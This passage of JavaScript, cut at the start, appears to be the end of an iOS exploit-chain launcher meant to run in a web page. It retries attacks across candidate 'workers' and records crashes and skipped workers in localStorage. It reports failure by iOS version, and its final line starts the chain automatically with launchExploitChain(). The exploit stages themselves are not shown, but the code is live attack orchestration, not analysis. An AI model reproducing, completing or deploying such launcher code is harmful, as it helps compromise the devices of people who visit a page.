            localStorage.setItem('__ds_inflight_ts', String(Date.now()));
        } catch (_) {}
        const ok = await runWorkerAttempt(code, candidate);
        try {
            localStorage.removeItem('__ds_inflight_worker');
            localStorage.removeItem('__ds_inflight_ts');
            if (ok) {
                localStorage.removeItem('__ds_crash_mid_' + candidate);
                localStorage.removeItem('__ds_crash_count_' + candidate);
                var left = (JSON.parse(localStorage.getItem('__ds_skip_workers') || '[]') || []).filter(function (x) { return x !== candidate; });
                localStorage.setItem('__ds_skip_workers', JSON.stringify(left));
            }
        } catch (_) {}
        if (ok) return;
        if (wi + 1 < runnable.length) {
            print('retrying with ' + runnable[wi + 1], true);
        }
    }
    print('fatal: all workers exhausted for iOS ' + (ios_version ? ios_version.join('.') : '?'), true);
}
launchExploitChain();
